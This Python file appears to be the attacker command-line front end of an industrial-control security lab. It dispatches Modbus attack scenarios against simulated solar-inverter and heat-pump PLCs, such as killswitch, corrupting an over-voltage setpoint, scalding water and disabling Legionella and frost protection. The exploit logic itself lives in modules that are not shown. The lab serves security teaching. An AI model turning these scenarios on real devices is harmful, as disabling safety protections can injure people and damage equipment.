"""The bad actor: a CLI of Modbus attack scenarios against the lab PLCs.

Solar inverter:

    python -m pwn_modbus.attacker recon       # fingerprint the exposed device
    python -m pwn_modbus.attacker dump         # read everything (no auth)
    python -m pwn_modbus.attacker killswitch   # turn the inverter off
    python -m pwn_modbus.attacker cap --pct 10 # throttle output to 10%
    python -m pwn_modbus.attacker overvolt     # corrupt a safety setpoint
    python -m pwn_modbus.attacker restore      # reset to safe defaults

Heat pump (defaults to the heat-pump port):

    python -m pwn_modbus.attacker hp-dump              # read all telemetry + setpoints
    python -m pwn_modbus.attacker freeze               # heating off in winter
    python -m pwn_modbus.attacker scald                # dangerously hot tap water
    python -m pwn_modbus.attacker legionella           # tank too cold + cycle off
    python -m pwn_modbus.attacker disable-protection   # frost + Legionella off (silent)
    python -m pwn_modbus.attacker compressor-abuse     # short-cycle / forced max run
    python -m pwn_modbus.attacker hp-restore           # reset to safe defaults

All scenarios target the local, simulated PLCs in this lab. Using them against any
system you do not own and have permission to test is illegal.
"""

from __future__ import annotations

import argparse
import asyncio

from .. import config
from . import exploits, hp_exploits, recon

_HP_SCENARIOS = {
    "hp-dump",
    "freeze",
    "scald",
    "legionella",
    "disable-protection",
    "compressor-abuse",
    "hp-restore",
}


def main() -> None:
    parser = argparse.ArgumentParser(
        prog="pwn-attacker",
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "--host",
        default=None,
        help="PLC host (default: solar host, or heat-pump host for hp-* scenarios)",
    )
    parser.add_argument(
        "--port",
        type=int,
        default=None,
        help="Modbus port (default: solar port, or heat-pump port for hp-* scenarios)",
    )
    parser.add_argument("--unit", type=int, default=None, help="Modbus unit id")

    sub = parser.add_subparsers(dest="scenario", required=True)
    # Solar inverter.
    sub.add_parser("recon", help="fingerprint the device over raw Modbus")
    sub.add_parser("dump", help="read all solar telemetry and setpoints")
    sub.add_parser("killswitch", help="disconnect the inverter (Conn=0)")
    p_cap = sub.add_parser("cap", help="throttle output via power limit")
    p_cap.add_argument("--pct", type=float, default=10.0, help="limit %% (default: %(default)s)")
    p_ov = sub.add_parser("overvolt", help="corrupt the over-voltage trip setpoint")
    p_ov.add_argument(
        "--vmax", type=float, default=210.0, help="new trip volts (default: %(default)s)"
    )
    sub.add_parser("restore", help="reset the inverter to safe defaults")
    # Heat pump.
    sub.add_parser("hp-dump", help="read all heat-pump telemetry and setpoints")
    sub.add_parser("freeze", help="turn heating off in winter (OnOff=0, SG blocked)")
    p_sc = sub.add_parser("scald", help="raise the hot-water setpoint to a scalding temperature")
    p_sc.add_argument(
        "--temp", type=float, default=70.0, help="DHW setpoint C (default: %(default)s)"
    )
    p_lg = sub.add_parser(
        "legionella", help="drop DHW temperature and disable the Legionella cycle"
    )
    p_lg.add_argument(
        "--temp", type=float, default=45.0, help="DHW setpoint C (default: %(default)s)"
    )
    sub.add_parser("disable-protection", help="disable frost protection and the Legionella cycle")
    sub.add_parser("compressor-abuse", help="remove cycle protection and force continuous max run")
    sub.add_parser("hp-restore", help="reset the heat pump to safe defaults")

    args = parser.parse_args()

    is_hp = args.scenario in _HP_SCENARIOS
    host = (
        args.host if args.host is not None else (config.HEATPUMP_HOST if is_hp else config.PLC_HOST)
    )
    port = (
        args.port if args.port is not None else (config.HEATPUMP_PORT if is_hp else config.PLC_PORT)
    )
    unit = (
        args.unit
        if args.unit is not None
        else (config.HEATPUMP_UNIT_ID if is_hp else config.PLC_UNIT_ID)
    )

    if args.scenario == "recon":
        recon.run(host, port, unit)
        return

    coro = {
        "dump": lambda: exploits.dump(host, port, unit),
        "killswitch": lambda: exploits.killswitch(host, port, unit),
        "cap": lambda: exploits.cap(host, port, unit, args.pct),
        "overvolt": lambda: exploits.overvolt(host, port, unit, args.vmax),
        "restore": lambda: exploits.restore(host, port, unit),
        "hp-dump": lambda: hp_exploits.dump(host, port, unit),
        "freeze": lambda: hp_exploits.freeze(host, port, unit),
        "scald": lambda: hp_exploits.scald(host, port, unit, args.temp),
        "legionella": lambda: hp_exploits.legionella(host, port, unit, args.temp),
        "disable-protection": lambda: hp_exploits.disable_protection(host, port, unit),
        "compressor-abuse": lambda: hp_exploits.compressor_abuse(host, port, unit),
        "hp-restore": lambda: hp_exploits.restore(host, port, unit),
    }[args.scenario]
    asyncio.run(coro())


if __name__ == "__main__":
    main()
